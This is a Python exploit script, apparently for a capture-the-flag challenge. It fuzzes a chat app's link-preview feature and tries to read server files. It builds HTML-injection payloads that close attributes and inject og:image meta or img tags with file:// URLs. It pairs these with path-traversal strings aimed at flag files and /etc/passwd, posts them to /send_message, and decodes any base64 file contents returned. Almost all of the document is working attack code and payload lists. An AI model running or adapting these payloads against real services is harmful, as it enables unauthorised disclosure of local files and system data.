#!/usr/bin/env python3
# fuzz_facebed.py
# Usage:
#   python3 fuzz_facebed.py --url 'http://chall.blackpinker.com:32930' --delay 0.6

import requests
import argparse
import time
import re
from urllib.parse import quote, quote_plus

DEFAULT_URL = "http://localhost:1337"

URL_TEMPLATES = [
    "https://facebook.com/story.php?x={}",
    "https://facebook.com/permalink.php?story_fbid={}",
    "https://facebook.com/post.php?u={}",
    "https://facebook.com/{}",
]

INJECTION_TEMPLATES = [
    # close href and insert meta
    '\"></a><meta property="og:image" content="file://{}" />',
    # single-quote variant
    "'></a><meta property='og:image' content='file://{}' />",
    # close head then insert meta then reopen
    '\"></head><meta property="og:image" content="file://{}" /></head><head>',
    # close title then insert meta then reopen
    '\"></title><meta property="og:image" content="file://{}" /><title>',
    # no quotes on meta attributes
    '></a><meta property=og:image content=file://{} />',
    # directly try img tag
    '\"></a><img src="file://{}" />',
    # simpler injection
    '\"><meta property="og:image" content="file://{}" />',
    # just break attribute then raw meta (edge cases)
    '\"></a><meta content="file://{}" property="og:image" />',
]

TRAVERSAL_VARIANTS = [
    "../../flag",
    "..%2F..%2Fflag",
    "%2E%2E/%2E%2E/flag",
    "../../../../app/chat-app/flag",
    "app/chat-app/flag",
    "chat-app/flag",
]

COMMON_PATHS = [
    "flag",
    "/flag",
    "flag.txt",
    "app/chat-app/flag",
    "/app/chat-app/flag",
    "/home/ctf/flag",
    "/root/flag",
    "/etc/passwd"
]

# Extra raw payloads (path traversal direct)
RAW_PAYLOADS = [
    "https://facebook.com/../../../../flag",
    "https://facebook.com/%2e%2e/%2e%2e/flag",
    "https://facebook.com/%2e%2e%2f%2e%2e%2fflag",
    "https://facebook.com/story.php?x=%22%3E%3Cmeta%20property%3D%22og:image%22%20content%3D%22file:///flag%22%20/%3E",
]

HEADERS = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Python/requests",
    "Content-Type": "application/json",
}

DATA_RE = re.compile(r"data:[^\"']+base64,([A-Za-z0-9+/=]+)")

def gen_payloads():
    payloads = []
    # combine templates
    for path in COMMON_PATHS + TRAVERSAL_VARIANTS:
        for inj in INJECTION_TEMPLATES:
            for t in URL_TEMPLATES:
                payload = t.format(inj.format(path))
                payloads.append(payload)
                # also encoded injection variant (quote whole injection)
                payloads.append(t.format(quote(inj.format(path), safe='')))
                payloads.append(t.format(quote_plus(inj.format(path))))
    # add some raw common payloads
    payloads.extend(RAW_PAYLOADS)
    # unique preserve order
    seen = set()
    out = []
    for p in payloads:
        if p not in seen:
            seen.add(p)
            out.append(p)
    return out

def try_payload(session, base_url, payload, save_dir=None):
    post_url = base_url.rstrip('/') + "/send_message"
    try:
        r = session.post(post_url, json={"message": payload}, timeout=10)
    except Exception as e:
        print("[!] Request error for payload:", e)
        return None
    try:
        js = r.json()
    except Exception:
        print("[!] Non-JSON response (status {}):\n{}".format(r.status_code, r.text[:400]))
        return None
    html = js.get("html","")
    bot = js.get("bot","")
    # print short summary
    print("\n--- PAYLOAD ---")
    print(payload)
    print("bot:", bot)
    snippet = html[:600].replace("\n","\\n")
    print("html snippet:", snippet)
    # save raw html for debugging
    if save_dir:
        fname = save_dir + "/resp_{}.html".format(abs(hash(payload)) % (10**8))
        with open(fname, "w", encoding="utf-8", errors="ignore") as f:
            f.write(html)
    # check for data:base64
    m = DATA_RE.search(html)
    if m:
        b64 = m.group(1)
        print("[+] Found base64 data in html (len={} bytes)".format(len(b64)))
        try:
            raw = __import__("base64").b64decode(b64)
            # save
            with open("found_flag.bin","wb") as f:
                f.write(raw)
            # also attempt to decode as text
            try:
                txt = raw.decode("utf-8")
                with open("found_flag.txt","w",encoding="utf-8") as f:
                    f.write(txt)
                print("[+] Decoded text saved to found_flag.txt")
                print("=== FLAG (preview) ===")
                print(txt[:500])
            except Exception:
                print("[+] Binary saved to found_flag.bin (couldn't decode as utf-8)")
        except Exception as e:
            print("[!] base64 decode failed:", e)
        return True
    # check for actual meta tag not escaped
    if '<meta property="og:image"' in html or "<meta property='og:image'" in html:
        print("[*] meta tag appears unescaped in returned HTML. Full html saved to file for inspection.")
        # save again explicitly
        with open("possible_meta.html","w", encoding="utf-8", errors="ignore") as f:
            f.write(html)
    return False

def main():
    parser = argparse.ArgumentParser(description="Fuzz exploit for Facebed/Chat-app chain")
    parser.add_argument("--url", "-u", default=DEFAULT_URL, help="Base URL of target (e.g. http://chall.blackpinker.com:32930)")
    parser.add_argument("--delay", "-d", type=float, default=0.6, help="Delay between requests (seconds)")
    parser.add_argument("--save", "-s", default="responses", help="Directory to save HTML responses (will be created)")
    args = parser.parse_args()

    import os
    if not os.path.isdir(args.save):
        os.makedirs(args.save, exist_ok=True)

    payloads = gen_payloads()
    print("[*] Generated {} payloads".format(len(payloads)))
    session = requests.Session()
    session.headers.update(HEADERS)

    for i, p in enumerate(payloads, 1):
        print("\n[{} / {}] Testing payload".format(i, len(payloads)))
        ok = try_payload(session, args.url, p, save_dir=args.save)
        if ok:
            print("[*] Success — data found and saved. Stopping further attempts.")
            break
        time.sleep(args.delay)
    else:
        print("\n[*] Done — no base64 result found in this run. Check saved HTMLs in '{}' for clues.".format(args.save))

if __name__ == "__main__":
    main()
